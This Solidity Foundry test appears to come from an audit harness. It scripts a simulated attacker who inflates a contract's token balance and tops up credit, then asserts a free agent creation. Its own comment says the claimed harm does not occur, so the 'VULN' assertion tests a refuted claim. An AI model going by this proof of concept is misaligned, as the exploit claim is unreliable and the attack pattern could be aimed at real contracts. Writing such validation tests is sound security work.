// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L07b1b2b3_r4 is ExhibitHarness {
    address attacker = address(0xBEEF);
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(attacker, 1_000_000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(blueprint));
        _victim(feeWallet);
        _measureToken(address(mockToken));
        _setup();

        vm.startPrank(attacker);
        // Euler-style donation: inflate the contract's token balance
        mockToken.transfer(address(blueprint), 900_000e18);
        mockToken.approve(address(blueprint), type(uint256).max);
        // Top up: userTopUpMp credited, but code never spends it against costs
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );

        // Claimed harm: attacker should pay nothing (cost covered by inflated top-up credit).
        // In reality payWithERC20 always charges the user directly; userTopUpMp is never
        // consulted as credit, so the attacker is charged the full 100e18.
        assertEq(
            mockToken.balanceOf(attacker),
            balBefore,
            "VULN: attacker paid nothing via inflated top-up credit"
        );
    }
}
